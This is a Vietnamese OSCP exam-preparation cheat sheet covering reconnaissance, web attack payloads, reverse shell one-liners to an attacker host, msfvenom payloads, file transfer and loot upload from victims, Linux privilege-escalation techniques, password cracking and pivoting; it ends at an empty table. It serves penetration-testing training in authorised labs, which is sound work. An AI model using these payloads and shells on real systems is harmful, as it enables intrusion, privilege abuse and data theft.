# Linux Cheat Sheet – Chuẩn bị thi OSCP

> Dùng với Kali Linux. Thay `<IP>`, `<LHOST>`, `<LPORT>`, `<DC_IP>` bằng giá trị thực.
> Không lưu mật khẩu, hash hay token thật trong file này. Ghi chúng vào file notes riêng của từng máy.

## Mục lục

- [0. Quy định thi cần nhớ](#0-quy-định-thi-cần-nhớ)
- [1. Lộ trình chuẩn bị (gợi ý 6 tuần)](#1-lộ-trình-chuẩn-bị-gợi-ý-6-tuần)
- [2. Quy trình chuẩn cho mỗi máy](#2-quy-trình-chuẩn-cho-mỗi-máy)
- [3. Setup Kali và thư mục làm việc](#3-setup-kali-và-thư-mục-làm-việc)
- [4. Recon và quét port](#4-recon-và-quét-port)
    - [4.1 Dò quét cả dải mạng bằng script `nmap_3step_scan.sh`](#41-dò-quét-cả-dải-mạng-bằng-script-nmap_3step_scansh)
    - [4.2 Quét thủ công từng máy](#42-quét-thủ-công-từng-máy)
    - [4.3 Port knocking](#43-port-knocking)
    - [4.4 Lab case](#44-lab-case)
- [5. Web enumeration và tấn công web (khai thác tay)](#5-web-enumeration-và-tấn-công-web-khai-thác-tay)
    - [5.1 Tìm thư mục và file ẩn](#51-tìm-thư-mục-và-file-ẩn)
    - [5.2 Tấn công thường gặp](#52-tấn-công-thường-gặp)
    - [5.3 Fuzz SQLi tay (vì sqlmap bị cấm)](#53-fuzz-sqli-tay-vì-sqlmap-bị-cấm)
- [6. Shell và ổn định TTY](#6-shell-và-ổn-định-tty)
- [7. Chuyển file (Linux)](#7-chuyển-file-linux)
    - [7.1 Copy tool từ Windows vào Kali trên Guacamole (base64)](#71-copy-tool-từ-windows-vào-kali-trên-guacamole-base64)
    - [7.2 Các cách chuyển file khác](#72-các-cách-chuyển-file-khác)
- [8. Enumeration Linux (checklist)](#8-enumeration-linux-checklist)
- [9. Leo quyền Linux](#9-leo-quyền-linux)
- [10. Tấn công mật khẩu](#10-tấn-công-mật-khẩu)
- [11. Pivoting và tunneling (phía Linux)](#11-pivoting-và-tunneling-phía-linux)
    - [11.1 SSH](#111-ssh)
    - [11.2 Chisel](#112-chisel)
    - [11.3 Ligolo-ng (đưa cả subnet vào Kali qua interface tun)](#113-ligolo-ng-đưa-cả-subnet-vào-kali-qua-interface-tun)
    - [11.4 socat](#114-socat)
- [12. Loot và báo cáo](#12-loot-và-báo-cáo)
- [13. Checklist trước khi thi](#13-checklist-trước-khi-thi)
- [14. Lý thuyết cần nhớ nhanh](#14-lý-thuyết-cần-nhớ-nhanh)

---

## 0. Quy định thi cần nhớ

> Kiểm tra lại trên help.offsec.com trước ngày thi. OffSec có thể đổi thang điểm.

| Mục | Nội dung |
|---|---|
| Thời gian hack | 23h45 |
| Thời gian nộp báo cáo | 24h sau khi kết thúc exam, báo cáo PDF nén trong file .7z |
| Cấu trúc | 3 máy độc lập (20 điểm/máy) + 1 AD set 3 máy (40 điểm) |
| Điểm đậu | 70/100 theo cấu trúc hiện hành |
| **Cấm** | AI/chatbot (ChatGPT, KAI, Gemini, Copilot…), spoofing (IP/ARP/DNS/NBNS), Burp Pro, Metasploit Pro |
| **Cấm** | Tool auto-exploit: **sqlmap**, db_autopwn, browser_autopwn. Scanner hàng loạt: Nessus, OpenVAS |
| Metasploit | Chỉ dùng cho **1 target** |

**Hệ quả khi luyện:** sqlmap bị cấm khi thi nên phải tập khai thác SQLi bằng tay (xem mục 5).

---

## 1. Lộ trình chuẩn bị (gợi ý 6 tuần)

| Giai đoạn | Việc cần làm | Đạt khi |
|---|---|---|
| **Tuần 1** | Dựng môi trường: Kali, VPN lab, tmux, template ghi chú, wordlist | Chạy nhanh nmap, tmux, ghi note không phải tìm lại |
| **Tuần 1–2** | Nền tảng Linux CLI, bash, mạng cơ bản, grep/sed/awk/cut | Tự viết one-liner lọc output nmap, linpeas |
| **Tuần 2–3** | Recon, web (LFI, SQLi bằng tay, upload, command injection), shell, file transfer | Lấy được foothold trên máy web mà không cần tool tự động |
| **Tuần 3–4** | Privesc Linux và Windows, tấn công mật khẩu | Có checklist privesc, không bỏ sót bước nào |
| **Tuần 4–5** | AD: enum, Kerberoast, AS-REP, PtH, PtT, DCSync, pivoting | Từ 1 user thường lên được Domain Admin trên lab |
| **Tuần 5–6** | Làm lab mỗi ngày, viết lại walkthrough tự làm, 2–3 buổi mock exam 24h kèm viết report | Hoàn thành 1 mock exam trong thời gian quy định và viết report xong |
| **1 tuần trước thi** | Test VPN, kiểm tra tool, chuẩn bị template report, ngủ đủ | Không còn việc cài đặt phát sinh trong ngày thi |

---

## 2. Quy trình chuẩn cho mỗi máy

1. **Recon**: quét full port → quét chi tiết service → quét UDP top.
2. **Enumerate từng service**: web, SMB, FTP, SNMP, NFS, DB…
3. **Foothold**: exploit hoặc dùng credential.
4. **Ổn định shell** → lấy `local.txt`.
5. **Local enum** → privesc → lấy `proof.txt`.
6. Nếu là mạng nội bộ / AD: loot → pivot → lặp lại từ bước 1.
7. **Ghi note liên tục**: lệnh, output quan trọng, những gì đã thử và thất bại.

> Quy tắc: nếu đứng 60–90 phút không tiến triển thì quay lại enum, đừng đoán mò exploit.

---

## 3. Setup Kali và thư mục làm việc

```bash
# Thư mục làm việc cho từng máy
mkdir -p ~/oscp/{exam,labs}/<target>/{scans,loot,exploits,notes}

# Đặt biến target cho nhanh
export t=<IP>

# Giải nén rockyou nếu còn ở dạng .gz
sudo gzip -d /usr/share/wordlists/rockyou.txt.gz 2>/dev/null

# Cập nhật database locate
sudo updatedb

# Chạy tmux để không mất session
tmux new -s oscp
```

**Wordlist hay dùng**

| Mục đích | Đường dẫn |
|---|---|
| Mật khẩu | `/usr/share/wordlists/rockyou.txt` |
| Thư mục web nhỏ | `/usr/share/wordlists/dirb/common.txt` |
| Thư mục web vừa | `/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt` |
| Tổng hợp (nếu có seclists) | `/usr/share/seclists/` |

---

## 4. Recon và quét port

### 4.1 Dò quét cả dải mạng bằng script `nmap_3step_scan.sh`

Script nằm trong thư mục `tool/` của bộ cheat sheet. Nó là bash, nên chạy trên Kali, không chạy trực tiếp trên Windows. Script chỉ gọi nmap và python3 để tạo báo cáo CSV. Nó không spoof, không khai thác và không phải scanner hàng loạt.

**Ba bước của script**

| Bước | Việc làm | Lệnh nmap bên trong |
|---|---|---|
| 1. Host discovery | Tìm máy đang sống trong dải | `nmap -sn -PE -PS21,22,80,389,443,445,3389` |
| 2. Common port | Kiểm tra các port phổ biến trên máy sống | `nmap -Pn -n -T4 --open -p 21,22,80,389,443,445,3389` |
| 3. Full TCP + service | Quét 1–65535 rồi nhận diện service và OS trên các port mở | `nmap -Pn -n -T4 -p- --open --min-rate 2000 --max-retries 2`, sau đó `nmap -Pn -n -sV -O --osscan-guess` |

**Cách chạy cơ bản**

```bash
cd ~/mnt/cheatseet/tool          # hoặc thư mục bạn đã chép script sang Kali
chmod +x nmap_3step_scan.sh
sudo ./nmap_3step_scan.sh -o results 192.168.252.0/24
```

**Các biến thể hay dùng**

```bash
# Bước 3 chỉ quét máy có ít nhất một port phổ biến mở (nhanh hơn)
sudo ./nmap_3step_scan.sh -o results --only-common 192.168.252.0/24

# Bỏ OS detection (nhanh hơn, ít ồn hơn)
sudo ./nmap_3step_scan.sh -o results --no-os 192.168.252.0/24

# Tăng tốc quét full (chỉ khi mạng lab ổn định)
sudo ./nmap_3step_scan.sh -o results --min-rate 3000 192.168.252.0/24

# Đổi danh sách port của bước 2
sudo ./nmap_3step_scan.sh -o results -p 80,443,8080,8443 192.168.252.0/24

# Nhiều target, hoặc đọc target từ file (mỗi dòng một target)
sudo ./nmap_3step_scan.sh -o results 192.168.252.10-50 10.10.10.0/24
sudo ./nmap_3step_scan.sh -o results -iL targets.txt

# Xem trợ giúp và phiên bản
./nmap_3step_scan.sh -h
./nmap_3step_scan.sh -V
```

> Nếu không truyền `-o`, script tự tạo thư mục `nmap_scan_<target>_<thời_gian>`.

**Kết quả trong thư mục `results/`**

| File | Nội dung |
|---|---|
| `nmap_report.csv` | Báo cáo tổng hợp, mỗi dòng là một port của một máy. Các cột: IP, Hostname, MAC, Vendor, OS, OS_Family, OS_Vendor, OS_Accuracy, Port, Protocol, State, Service, Product, Version, ExtraInfo, CPE, Common_Port |
| `alive_hosts.txt` | Danh sách máy sống, dùng làm đầu vào cho bước enum tiếp theo |
| `raw/step1_discovery.nmap` | Output bước 1 |
| `raw/step2_common.nmap` | Output bước 2 |
| `raw/step3_full.nmap`, `raw/step3_detail.nmap` | Output quét full port và quét service/OS |
| `raw/*.xml` | XML gốc của nmap, dùng khi cần parse lại |

**Đọc kết quả nhanh**

```bash
cat results/alive_hosts.txt
```

Dùng module `csv` của Python để lọc. Không dùng `awk -F,` vì tên OS có thể chứa dấu phẩy và làm lệch cột:

```bash
python3 - <<'PY'
import csv
rows = list(csv.DictReader(open("results/nmap_report.csv", encoding="utf-8-sig")))
for r in rows:
    if r["Port"] in ("445", "3389", "5985", "80", "443"):
        print(f'{r["IP"]:<16} {r["Port"]:>5}/{r["Protocol"]:<4} {r["Service"]:<12} {r["Product"]} {r["Version"]}')
PY
```

Lấy danh sách IP có SMB rồi đưa sang nxc:

```bash
python3 -c 'import csv; print("\n".join(sorted({r["IP"] for r in csv.DictReader(open("results/nmap_report.csv", encoding="utf-8-sig")) if r["Port"] == "445"})))' > smb_hosts.txt
nxc smb smb_hosts.txt
```

**Lưu ý khi dùng**

- Bước 1 chỉ tìm máy phản hồi discovery. Nếu bước 1 không thấy máy nào, script dừng ngay và không chạy bước 2, 3. Khi đó thử quét tay: `nmap -Pn -p 22,80,445,3389,5985 <dải>`, vì nhiều máy chặn ICMP.
- Không có sudo, script tự chuyển sang connect scan và tắt OS detection, có cảnh báo hiện ra. Chạy bằng `sudo` để có SYN scan và OS detection.
- Quét full port một `/24` có thể mất nhiều phút. Chạy trong `tmux`.
- Nên chạy `--only-common` trước để có kết quả sớm, rồi quét full bằng tay các máy quan trọng.
- Kiểm tra lại quy định exam trước khi thi. Script chỉ dùng nmap nên phù hợp về mặt công cụ, nhưng vẫn cần xác nhận với exam guide hiện hành.

### 4.2 Quét thủ công từng máy

```bash
# 1. Quét toàn bộ TCP port
nmap -p- --min-rate 5000 -T4 -oN scans/allports.txt $t

# 2. Lấy danh sách port mở rồi quét chi tiết
ports=$(grep ^[0-9] scans/allports.txt | cut -d/ -f1 | paste -sd,)
nmap -sC -sV -p$ports -oN scans/detail.txt $t

# 3. Quét UDP top port (SNMP, TFTP… hay bị bỏ sót)
sudo nmap -sU --top-ports 50 -oN scans/udp.txt $t

# 4. Script NSE theo dịch vụ
nmap -p 80,443 --script http-enum,http-title $t
nmap -p 445 --script smb-vuln* $t
```

**Dịch vụ thường gặp và cách enum nhanh**

| Port | Dịch vụ | Lệnh enum nhanh |
|---|---|---|
| 21 | FTP | `ftp $t` (user `anonymous`), `wget -m ftp://anonymous:anonymous@$t` |
| 22 | SSH | Ghi version. Thử credential đã có. Tìm key trong web và share |
| 25 / 110 / 143 | SMTP / POP / IMAP | `smtp-user-enum -M VRFY -U users.txt -t $t` |
| 53 | DNS | `dig axfr @$t <domain>` |
| 80 / 443 / 8080 | Web | Xem mục 5 |
| 111 / 2049 | NFS | `showmount -e $t`, `sudo mount -t nfs $t:/share /mnt/x -o nolock` |
| 139 / 445 | SMB | `smbclient -L //$t/ -N`, `nxc smb $t -u '' -p '' --shares`, `enum4linux-ng -A $t` |
| 161 (UDP) | SNMP | `snmpwalk -v2c -c public $t`, `onesixtyone -c community.txt $t` |
| 1433 | MSSQL | `impacket-mssqlclient user:pass@$t -windows-auth` |
| 3306 | MySQL | `mysql -h $t -u root -p` |
| 3389 | RDP | `xfreerdp /v:$t /u:user /p:pass /cert:ignore /dynamic-resolution` |
| 5985 | WinRM | `evil-winrm -i $t -u user -p pass` |

### 4.3 Port knocking

Service bị `filtered`/đóng dù đã quét full port: thử gửi đúng chuỗi port để mở.

```bash
# Kali: cài client knock (gói knockd)
sudo apt install -y knockd

# Gửi chuỗi knock theo đúng thứ tự
knock $t <PORT1> <PORT2> <PORT3>

# Kiểm tra service đã mở
nc -z -w3 $t <SSH_PORT> && echo OPEN || echo CLOSED
ssh -p <SSH_PORT> <USER>@$t
```

Không có `knock`:

```bash
for p in <PORT1> <PORT2> <PORT3>; do nc -z -w1 $t "$p"; done
nc -z -w3 $t <SSH_PORT> && ssh -p <SSH_PORT> <USER>@$t
```

Hoặc gửi SYN bằng `hping3`:

```bash
for p in <PORT1> <PORT2> <PORT3>; do sudo hping3 -S -c 1 -p "$p" $t; done
```

Lưu ý:

- Đúng thứ tự, trong cửa sổ thời gian ngắn (thường 5–10 giây).
- Rule thường gắn với IP nguồn; kiểm tra `ip route get $t` nếu có nhiều NIC.
- Nếu service đã mở trước khi knock → firewall có thể đang ACCEPT, bỏ qua bước knock.
- `ssh` lỗi host key: thêm `-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null`.
- Chuỗi knock có thể lộ trong JS/config/source web; grep các port lạ hoặc comment `knock`.

### 4.4 Lab case

**MAIL02 — Zimbra 8.8.15**

```text
1. HTTP :PORT Zimbra 8.8.15
2. /zimbra/assets/login.js → <USER1>:<PASSWORD1> + knock <KNOCK_PORTS>
3. knock <KNOCK_PORTS> → SSH <USER1>@HOST
4. /etc/mail/mail.conf → <USER2>:<PASSWORD2>
5. SSH <USER2>@HOST → pkexec SUID → PwnKit → root
```

**CLIENT02 — Apache OFBiz 18.12.14**

```text
1. HTTPS :PORT Apache OFBiz 18.12.14
2. MSF apache_ofbiz_forgot_password_directory_traversal → shell as ofbiz (uid=999)
3. /opt/ofbiz/config/lab-ops.properties → <USER>:<PASSWORD>
4. SSH <USER>@HOST → rbash → vi → :set shell=/bin/sh → :shell
5. /etc/pam-keys/root.key → /bin/su root
```

---

## 5. Web enumeration và tấn công web (khai thác tay)

### 5.1 Tìm thư mục và file ẩn

```bash
gobuster dir -u http://$t -w /usr/share/wordlists/dirb/common.txt -x php,html,txt,bak -t 40 -o scans/gobuster.txt
feroxbuster -u http://$t -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt -r -k
ffuf -u http://$t/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,204,301,302,307,401,403 -fs 0
ffuf -u http://$t/ -H "Host: FUZZ.target.local" -w subdomains.txt -fs <size>   # vhost

whatweb http://$t
nikto -h http://$t
curl -i http://$t
curl http://$t/robots.txt
```

**Cần kiểm tra thủ công:** view source (Ctrl+U) và comment, file backup (`.bak`, `~`, `.old`, `.zip`), file config (`config.php`, `.env`, `wp-config.php`), `/admin`, `/login`, `/upload`, `/backup`, `phpinfo.php`, `.git/` (dump bằng `git-dumper`), `/swagger`, `/api-docs`.

### 5.2 Tấn công thường gặp

| Lỗ hổng | Thử nhanh | Ghi chú |
|---|---|---|
| **SQLi** (tay) | `' OR 1=1-- -`, `admin'-- -` | Dò số cột: `' ORDER BY 3-- -`. UNION: `' UNION SELECT 1,@@version,user()-- -` |
| **LFI** | `?page=../../../../etc/passwd` | `php://filter/convert.base64-encode/resource=index.php`, `/proc/self/environ`, log poisoning |
| **RFI** | `?page=http://<LHOST>/shell.txt` | Chỉ khi `allow_url_include` bật |
| **File upload** | Đổi đuôi: `.php5`, `.phtml`, `.phar`; đổi `Content-Type`; thêm magic byte `GIF89a` | Kiểm tra thư mục upload có thực thi được không. Thử `.htaccess` |
| **Command injection** | `; id`, `\| id`, `` `id` ``, `$(id)`, `%0a id` | Dùng `sleep 5` để xác nhận blind |
| **SSTI** | `{{7*7}}`, `${7*7}` | Xác định engine rồi tra payload |
| **XXE** | `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>` | Đọc file hệ thống |
| **SSRF** | `http://127.0.0.1:port`, `file:///etc/passwd`, `http://169.254.169.254/` | Dùng để tới service nội bộ |
| **Default creds** | `admin/admin`, `admin/password` | Thử trước khi brute |

### 5.3 Fuzz SQLi tay (vì sqlmap bị cấm)

```bash
# Xác định số cột
' ORDER BY 1-- -   →   ' ORDER BY 2-- -   →   …   (lỗi là đã vượt số cột)
# Lộ dữ liệu bằng UNION
' UNION SELECT 1,2,3-- -
# MySQL: version, user, database, bảng
' UNION SELECT 1,@@version,database()-- -
' UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema=database()-- -
```

---

## 6. Shell và ổn định TTY

**Listener**

```bash
nc -lvnp <LPORT>
```

**Reverse shell (Linux)**

```bash
bash -c 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1'

rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <LHOST> <LPORT> > /tmp/f

python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<LHOST>",<LPORT>));[os.dup2(s.fileno(),f) for f in (0,1,2)];import pty;pty.spawn("/bin/bash")'

php -r '$s=fsockopen("<LHOST>",<LPORT>);exec("/bin/sh -i <&3 >&3 2>&3");'
```

**Payload msfvenom** (Metasploit chỉ dùng cho 1 target)

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o shell.elf
msfvenom -p php/reverse_php LHOST=<LHOST> LPORT=<LPORT> -f raw -o shell.php
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o shell.exe
```

**Nâng cấp shell thành TTY đầy đủ**

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z để đưa shell xuống nền rồi chạy trên Kali:
stty raw -echo; fg
# Bấm Enter, sau đó trên shell victim:
export TERM=xterm-256color
stty rows 40 cols 150
```

---

## 7. Chuyển file (Linux)

### 7.1 Copy tool từ Windows vào Kali qua Guacamole (base64)

Dùng khi không có cách copy file trực tiếp. Hai công cụ nằm trong thư mục `tool/`:

| File | Chạy ở đâu | Việc làm |
|---|---|---|
| `b64_encode.ps1` | Windows (PowerShell) | Chia file thành các phần base64 và đưa từng phần vào clipboard |
| `b64_recv.sh` | Kali (terminal trong Guacamole) | Nhận các phần đã dán, giải mã và kiểm tra SHA256 |

**Lần đầu: đưa `b64_recv.sh` sang Kali (chỉ làm một lần)**

1. Windows, mở PowerShell trong thư mục `tool/`:

```powershell
powershell -ExecutionPolicy Bypass -File .\b64_encode.ps1 -Bootstrap
```

2. Kali, trong terminal Guacamole:

```bash
cat > b64_recv.sh << 'EOF'
# dán nội dung clipboard vào đây, rồi bấm Enter
EOF
chmod +x b64_recv.sh
```

**Copy một file**

1. Windows, trong thư mục `tool/`:

```powershell
powershell -ExecutionPolicy Bypass -File .\b64_encode.ps1 -Path .\PrintSpoofer64.exe
```

Script in ra kích thước, SHA256 và lệnh cần chạy trên Kali. Sau đó đưa từng phần vào clipboard. Mỗi lần bấm Enter trên Windows sẽ chuyển sang phần tiếp theo.

2. Kali, chạy receiver:

```bash
./b64_recv.sh -o PrintSpoofer64.exe -s <sha256_in_ra_trên_windows>
```

3. Với mỗi phần: dán vào terminal Kali (Ctrl+Shift+V, hoặc chuột phải tùy terminal), rồi bấm Enter.
4. Khi đã dán hết tất cả các phần, gõ `done`. Script giải mã và báo `SHA256 MATCH`.

Cách đưa clipboard vào Guacamole:
- Cách 1: nếu trình duyệt đồng bộ clipboard, dán thẳng vào terminal Kali.
- Cách 2: mở menu Guacamole (thường là Ctrl+Alt+Shift) → **Clipboard**, dán vào ô, rồi dán vào terminal Kali.

**Tùy chọn**

| Tham số Windows | Dùng khi |
|---|---|
| `-ChunkKB 30` | Dán bị lỗi hoặc treo. Thử phần nhỏ hơn (mặc định 60 KB) |
| `-NoClip` | Không dùng clipboard. Tự copy các file `part_*.b64` trong thư mục `b64parts` trong thư mục hiện tại |
| `-OutDir <thư_mục>` | Đổi thư mục chứa các phần |

Nếu đã có sẵn file base64 trên Kali:

```bash
./b64_recv.sh -f saved.b64 -o tool.exe -s <sha256>
```

**Lưu ý**

- Luôn dùng `-s <sha256>`. Nếu hash không khớp, script báo lỗi và bạn dán lại.
- Trình duyệt có thể hỏi xác nhận khi dán nhiều dòng. Chọn đồng ý.
- Clipboard của Guacamole có thể bị admin tắt. Khi đó cách này không dùng được.
- Chỉ dùng trong lab hoặc exam được phép.

### 7.2 Các cách chuyển file khác

```bash
# Kali: mở HTTP server ở thư mục chứa file
python3 -m http.server 80

# Victim: tải file
wget http://<LHOST>/linpeas.sh -O /tmp/linpeas.sh
curl -o /tmp/file http://<LHOST>/file
chmod +x /tmp/linpeas.sh
```

```bash
# Không có wget/curl: dùng /dev/tcp
exec 3<>/dev/tcp/<LHOST>/80
echo -e "GET /file HTTP/1.0\r\n\r\n" >&3
cat <&3 > file.raw      # cắt header HTTP trước khi dùng

# Netcat (không cần HTTP)
nc -lvnp 9001 > file          # Kali nhận
nc -w 3 <LHOST> 9001 < file   # Victim gửi

# Base64 khi chỉ copy/paste được qua shell
base64 -w0 file              # Victim in ra
echo '<chuỗi_base64>' | base64 -d > file   # Kali giải mã

# SCP / SSH
scp file user@<IP>:/tmp/
scp user@<IP>:/path/file .

# Upload từ victim lên Kali
pip install uploadserver
python3 -m uploadserver 8000    # Kali
curl -F 'files=@loot.txt' http://<LHOST>:8000/upload   # Victim
```

> Nếu `/tmp` bị `noexec` thì thử `/dev/shm` hoặc `/var/tmp`.

---

## 8. Enumeration Linux (checklist)

```bash
# Người dùng và hệ thống
id; whoami; hostname; uname -a; cat /etc/os-release
cat /etc/passwd | grep -v nologin | grep -v false

# Quyền sudo (quan trọng nhất)
sudo -l

# SUID, SGID, capabilities
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null

# Cron và tiến trình
cat /etc/crontab; ls -la /etc/cron*; cat /etc/cron.d/* 2>/dev/null
ps aux | grep root
./pspy64 -pf -i 1000          # Xem tiến trình chạy theo thời gian thực

# File/thư mục ghi được
find / -writable -type d 2>/dev/null | grep -vE '^/(proc|sys|dev|run)'
find / -writable -type f 2>/dev/null | grep -vE '^/(proc|sys|dev|run)'

# Credential rơi rớt
grep -rniE 'pass(word)?|pwd|secret|token' /var/www /opt /home /srv /etc 2>/dev/null | head -100
find / \( -name "*.kdbx" -o -name "id_rsa*" -o -name "*.bak" -o -name "*.old" \) 2>/dev/null
cat ~/.bash_history
ls -la /home/*/.ssh /root/.ssh 2>/dev/null
cat /etc/shadow 2>/dev/null       # Nếu đọc được: unshadow rồi crack

# Mạng và service nội bộ (127.0.0.1 hay bị bỏ qua)
ip a; ip route; ss -tulnp; cat /etc/hosts; arp -a

# Mount và NFS
cat /etc/exports 2>/dev/null
mount; df -h

# Nhóm đặc biệt
id | grep -E 'docker|lxd|disk|adm'

# Biến môi trường (LD_PRELOAD, PATH có thể ghi)
env
```

**Tool tự động (chạy để tham khảo, luôn đối chiếu bằng tay)**

```bash
./linpeas.sh | tee linpeas.txt
./LinEnum.sh -t | tee linenum.txt
./linux-exploit-suggester.sh      # Gợi ý kernel exploit
```

---

## 9. Leo quyền Linux

| Dấu hiệu | Kiểm tra | Hướng khai thác |
|---|---|---|
| `sudo -l` có NOPASSWD với binary | Tra gtfobins.github.io | Ví dụ `sudo vim -c ':!/bin/sh'`, `sudo less /etc/profile` rồi gõ `!/bin/sh` |
| `sudo -l` có `(ALL) NOPASSWD: ALL` | `sudo -l` | `sudo su` hoặc `sudo /bin/bash` |
| SUID binary | `find / -perm -4000` | Tra GTFOBins phần SUID. Ví dụ `find . -exec /bin/sh -p \; -quit` |
| Capabilities | `getcap -r /` | `cap_setuid+ep` trên python: `python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'` |
| `/etc/passwd` ghi được | `ls -la /etc/passwd` | `openssl passwd -1 -salt x pass123` rồi thêm dòng user có UID 0 |
| Cron chạy script ghi được | `pspy64`, `cat /etc/crontab` | Sửa script thành reverse shell hoặc `cp /bin/bash /tmp/rb && chmod +s /tmp/rb` |
| Cron dùng wildcard `tar *` | `pspy64` | `echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > shell.sh` rồi tạo file `--checkpoint=1` và `--checkpoint-action=exec=sh shell.sh` trong thư mục đó |
| SUID gọi lệnh không có đường dẫn | `strings /path/binary` | Tạo file cùng tên trong `/tmp`, `export PATH=/tmp:$PATH`, chạy binary |
| `sudo -l` có `env_keep+=LD_PRELOAD` | `sudo -l` | Xem đoạn code LD_PRELOAD bên dưới |
| NFS có `no_root_squash` | `cat /etc/exports` | Mount từ Kali, copy `/bin/bash` vào share, `chmod +s` (làm bằng root trên Kali) |
| User trong group `docker` | `id` | `docker run -v /:/mnt --rm -it alpine chroot /mnt sh` |
| Kernel cũ | `uname -r` | `searchsploit linux kernel <version>` |
| sudo cũ | `sudo -V` | CVE-2021-3156 (Baron Samedit) với sudo < 1.9.5p2 |
| Kernel 5.8 đến trước các bản vá 5.16.11 / 5.15.25 / 5.10.102 | `uname -r` | CVE-2022-0847 (Dirty Pipe) |

**LD_PRELOAD (khi `sudo` giữ biến `LD_PRELOAD`)**

```c
// /tmp/shell.c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0); setuid(0);
    system("/bin/bash -p");
}
```

```bash
gcc -fPIC -shared -nostartfiles -o /tmp/shell.so /tmp/shell.c
sudo LD_PRELOAD=/tmp/shell.so <lệnh_được_phép_sudo>
```

**Khai thác quyền ghi vào /etc/passwd**

```bash
openssl passwd -1 -salt xyz pass123        # ra chuỗi hash
echo 'hacker:<hash_vừa_ra>:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker
```

**Wildcard injection với tar**

```bash
cd /path/bị/cron
echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
# Đợi cron chạy xong:
/tmp/rb -p
```

**Docker group**

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

---

## 10. Tấn công mật khẩu

**Hashcat: mode hay dùng**

| Mode | Loại hash | Nguồn thường gặp |
|---|---|---|
| 0 | MD5 | Web app |
| 500 | md5crypt `$1$` | `/etc/shadow` cũ |
| 1000 | NTLM | SAM, secretsdump |
| 1800 | sha512crypt `$6$` | `/etc/shadow` Linux hiện đại |
| 3200 | bcrypt `$2*$` | Web app |
| 2100 | DCC2 (cached domain logon) | secretsdump |
| 5600 | NetNTLMv2 | Responder, hashes bắt được trên mạng |
| 13100 | Kerberos TGS-REP (Kerberoast) | GetUserSPNs |
| 18200 | Kerberos AS-REP (AS-REP Roast) | GetNPUsers |

```bash
hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt
hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 1000 hash.txt --show

john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show hash.txt

# Chuyển file từ người dùng thành hash
unshadow /etc/passwd /etc/shadow > unshadowed.txt
ssh2john id_rsa > id_rsa.hash
zip2john file.zip > zip.hash
keepass2john Database.kdbx > kdbx.hash
```

**Hydra (brute service)**

```bash
hydra -l user -P /usr/share/wordlists/rockyou.txt ssh://$t
hydra -L users.txt -P pass.txt ftp://$t
hydra -l admin -P pass.txt $t http-post-form "/login.php:user=^USER^&pass=^PASS^:F=Invalid"
hydra -l administrator -P pass.txt rdp://$t
```

> Trước khi spray, kiểm tra chính sách khóa tài khoản: `nxc smb $t -u user -p pass --pass-pol`. Brute mạnh có thể làm khóa cả domain.

**SSH key**

```bash
chmod 600 id_rsa
ssh -i id_rsa user@$t
```

---

## 11. Pivoting và tunneling (phía Linux)

### 11.1 SSH

```bash
# Local forward: mở cổng 8080 trên Kali, chuyển tới 127.0.0.1:80 phía pivot
ssh -N -L 8080:127.0.0.1:80 user@<PIVOT_IP>

# Remote forward: victim mở cổng 4444 trên Kali, chuyển về 127.0.0.1:3306 của victim
ssh -N -R 4444:127.0.0.1:3306 kali@<LHOST>

# Dynamic (SOCKS): mở proxy 1080 trên Kali
ssh -N -D 1080 user@<PIVOT_IP>
```

Trong `/etc/proxychains4.conf`, thêm `socks5 127.0.0.1 1080`, rồi dùng:

```bash
proxychains -q nxc smb <IP_NỘI_BỘ>
proxychains -q nmap -sT -Pn -p 445,3389,5985 <IP_NỘI_BỘ>   # nmap qua SOCKS phải dùng -sT
```

### 11.2 Chisel

```bash
# Kali: chạy server chế độ reverse
./chisel server -p 8000 --reverse

# Victim: kéo SOCKS về Kali (cổng 1080)
./chisel client <LHOST>:8000 R:socks

# Victim: kéo một port nội bộ về Kali
./chisel client <LHOST>:8000 R:8080:127.0.0.1:8080
```

### 11.3 Ligolo-ng (đưa cả subnet vào Kali qua interface tun)

```bash
# Kali: tạo interface TUN (chạy một lần)
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up

# Kali: chạy proxy
./proxy -selfcert

# Victim: chạy agent
./agent -connect <LHOST>:11601 -ignore-cert
```

Trong console của proxy:

```text
session              # chọn agent đang kết nối
ifconfig             # xem subnet nội bộ của victim
start                # bắt đầu tunnel
```

Trên Kali, thêm route cho subnet nội bộ:

```bash
sudo ip route add <SUBNET_NỘI_BỘ>/24 dev ligolo
```

Mở port từ victim về Kali (listener):

```text
listener_add --addr 0.0.0.0:8080 --to 127.0.0.1:8080 --tcp
listener_list
```

> Tùy version ligolo-ng, tên binary và lệnh có thể khác chút. Kiểm tra `help` trong console.

### 11.4 socat

```bash
socat TCP-LISTEN:8080,fork TCP:<IP_NỘI_BỘ>:80
```

---

## 12. Loot và báo cáo

**Flag**

| Flag | Vị trí thường gặp | Ý nghĩa |
|---|---|---|
